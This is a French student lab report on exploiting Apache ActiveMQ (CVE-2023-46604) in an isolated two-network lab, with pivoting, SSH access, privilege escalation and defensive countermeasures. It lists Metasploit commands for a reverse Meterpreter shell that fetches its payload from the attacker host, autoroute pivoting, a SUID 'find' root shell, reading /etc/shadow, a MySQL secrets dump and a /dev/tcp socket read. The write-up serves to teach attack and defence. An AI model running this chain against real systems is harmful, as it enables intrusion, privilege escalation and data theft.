# TP6 — Exploitation & post-exploitation : entrer, pivoter, monter root (Sofiane Amqrane HE202525)
 
Labo à deux réseaux dans la VM : réseau **exposé** `172.23.0.0/24` (où se trouve mon conteneur d'attaque `tp6-attack` et le service **ActiveMQ** `172.23.0.10`) et réseau **interne** `172.24.0.0/24` (SSH, portail, base de données, service de flag), injoignable directement. Seul ActiveMQ est **dual-homed** → il sert de **pivot** une fois compromis. Question du jour : *jusqu'où un attaquant va-t-il avec le premier serveur compromis, et où l'arrêter ?*
 
 
---
 
## Mission 0 — Nommer le service exposé et sa version
- **Scan ciblé** (le port n'est pas dans le top 1000) : `nmap -sV -p61616,8161 172.23.0.10`.
- **Service :** Apache **ActiveMQ**, broker **5.17.3** (confirmé dans la console `http://localhost:28161/`, admin/admin → *Manage ActiveMQ broker*).
- **CVE :** **CVE-2023-46604** (RCE par désérialisation OpenWire). **CVSS 10.0**, au **catalogue KEV de la CISA** (exploitée activement, utilisée par des **ransomwares**).
 
## Mission 1 — Obtenir une session (RCE ActiveMQ)
Module : `exploit/multi/misc/apache_activemq_rce_cve_2023_46604`. Dans `msfconsole` :
```
search activemq
use exploit/multi/misc/apache_activemq_rce_cve_2023_46604
set RHOSTS 172.23.0.10
set RPORT 61616
show targets        # choisir la cible Linux
set TARGET <n Linux>
set payload cmd/linux/http/x64/meterpreter/reverse_tcp
set LHOST 172.23.0.2
set FETCH_SRVHOST 172.23.0.2
# FETCH_SRVPORT laissé par défaut si besoin
check
exploit
```
Le payload simple `linux/x64/meterpreter/reverse_tcp` est **refusé** ; on prend le **FETCH** (`cmd/linux/http/...`) : la cible **télécharge** le meterpreter en HTTP depuis moi (172.23.0.2).
**Résultat :** session Meterpreter ouverte ; `getuid` → **root** ; `sysinfo` → machine **`activemq`** (Debian 11.4, x64/linux). (Note : le serveur FETCH démarrait sur 8080 déjà pris → `set FETCH_SRVPORT 8888`.)
**Pourquoi :** version exposée → CVE connue → module Metasploit → session. ActiveMQ **désérialise** un objet client et une classe Spring fait charger un XML distant = RCE.
**Défense :** *patch management*, **ne pas exposer** le port 61616, WAF en amont.
 
**Capture :** la session Meterpreter + `getuid` (root) : 

<img width="477" height="131" alt="tp6-session-root" src="https://github.com/user-attachments/assets/43340488-e8ce-48e7-8fda-f02edff23def" />
 
## Mission 2 — Router l'interne et le scanner (pivot)
- Vérifier que l'interne est injoignable en direct : `ping -c1 172.24.0.5` (depuis le conteneur) → échec.
- Ajouter la route par la session (dans le meterpreter) : `run autoroute -s 172.24.0.0/24`.
- Scanner par la session : `background`, puis
```
use auxiliary/scanner/portscan/tcp
set RHOSTS 172.24.0.4-6
set PORTS 22,80,3306,8080
run
```
**Résultat attendu :** **80**, **3306**, **8080** ouverts côté interne, alors que le conteneur ne les joint toujours pas en direct → le trafic **passe par la session** (pivot).
**Pivot :** ActiveMQ est **dual-homed** (une patte dans chaque réseau) ; une fois root dessus, Metasploit route l'interne **à travers** la session. **Moyens de pivot :** `autoroute`/`route` (route les modules Metasploit par la session), `socks` (proxy SOCKS pour des outils externes).
**Défense :** **network segmentation**, deny par défaut entre zones, bastion dédié.
 
## Mission 3 — Entrer sur le serveur interne (SSH) et énumérer
Creds fournis (comme après un vol/fuite/phishing) : **`jump` / `jump3r!`** sur `172.24.0.3:22` (joignable par la route).
```
use auxiliary/scanner/ssh/ssh_login
set RHOSTS 172.24.0.3
set USERNAME jump
set PASSWORD jump3r!
run
sessions -i <n>       # shell en jump
id ; hostname
find / -perm -4000 2>/dev/null
```
**SUID anormal repéré :** **`find`** (ne devrait pas être SUID root). ⟨liste des SUID⟩
**Défense :** mot de passe faible → **creds forts + MFA**, restriction par IP, fail2ban.
 
## Mission 4 — Monter root via le SUID, lire la base
`find` est SUID root → via GTFOBins (`find`, section SUID), on obtient un shell qui **garde les privilèges** (`-p`) :
```
find . -exec /bin/sh -p \; -quit
id                      # euid=0(root)
head -n1 /etc/shadow    # preuve de lecture root
```
Pourquoi : `find` tourne avec l'**euid de son propriétaire (root)** et peut lancer un programme (`-exec`) ; `sh -p` **conserve** l'euid privilégié.
Puis la base interne (`background`, `y`) :
```
use auxiliary/admin/mysql/mysql_sql
set RHOSTS 172.24.0.5
set USERNAME root
set PASSWORD int3rnal
set SQL select * from corpdb.secrets
run
```
**Flag base de données :** ⟨…⟩
**Défense :** **least privilege**, audit des SUID, `no_new_privs` ; secrets jamais en clair en base.
 
## Mission 5 — Flag du service de flag depuis l'interne
Depuis le **shell root interne**, ouvrir un socket brut vers le service de flag (pas de client HTTP nécessaire) :
```
exec 3<>/dev/tcp/172.24.0.6/8080; cat <&3
```
**Flag service :** ⟨…⟩
Ce service n'est joignable **que** depuis l'interne, où je suis root : dernière preuve de l'ampleur du pivot.
 
## Mission 6 — Défense de chaque étape (parade + risque résiduel)
| Marche | Ce qui l'a permise | Parade (anglais) | Risque résiduel |
|---|---|---|---|
| RCE ActiveMQ | broker 5.17.3 exposé, désérialisation OpenWire | **patch management** + ne pas exposer 61616 + WAF | 0-day futur ; un service interne reste exploitable si re-exposé |
| Pivot vers l'interne | machine compromise dual-homed, aucun filtrage | **network segmentation**, deny-by-default entre zones, bastion | si l'hôte pivot est légitimement dual-homed, un compromis rouvre le chemin |
| SSH serveur interne | mot de passe faible, pas de MFA | **strong creds + MFA**, restriction IP, fail2ban | phishing/vol de token de session contourne le mot de passe |
| Escalade root | bit SUID sur `find` | **least privilege**, audit des SUID, `no_new_privs` | autres vecteurs de privesc (kernel, sudo mal configuré, capabilities) |
 
## Pour l'examen
- **Version exposée → CVE → module → session :** une bannière de version mène à une CVE connue, un module Metasploit, puis une session.
- **SUID + GTFOBins :** un binaire SUID root exécute du code avec l'euid root ; GTFOBins liste comment en sortir un shell privilégié.
- **Pivot dual-homed :** le service exposé touchant les deux réseaux, le compromettre ouvre l'interne ; la **segmentation** le bloque.
- **autoroute / route / socks :** router les modules MSF par la session (autoroute/route) ou exposer un proxy SOCKS pour des outils externes.
- **Parade par étape + risque résiduel** : chaque marche a sa défense, mais aucune n'est totale → défense en profondeur.